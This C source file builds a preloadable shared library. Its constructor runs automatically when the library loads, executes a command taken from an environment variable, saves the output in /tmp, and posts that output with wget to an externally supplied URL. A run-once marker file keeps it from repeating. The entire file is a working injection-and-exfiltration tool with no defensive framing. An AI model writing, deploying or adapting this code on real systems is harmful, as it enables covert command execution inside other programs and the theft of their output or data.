#define _GNU_SOURCE
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) static void s3init(void) {
	const char *url = getenv("S3_URL");
	const char *cmd = getenv("S3_CMD");
	if (!url || !cmd)
		return;
	if (access("/tmp/.s3done", F_OK) == 0)
		return; /* run once */
	int fd = open("/tmp/.s3done", O_CREAT | O_EXCL | O_WRONLY, 0644);
	if (fd < 0)
		return;
	close(fd);
	char buf[8192];
	snprintf(buf, sizeof buf,
	         "( %s ) > /tmp/s3out 2>&1; wget -q -T 5 -O /dev/null "
	         "--post-file=/tmp/s3out '%s'",
	         cmd, url);
	system(buf); /* synchronous */
}
// gcc -shared -fPIC -O2 -o preload.so preload.c
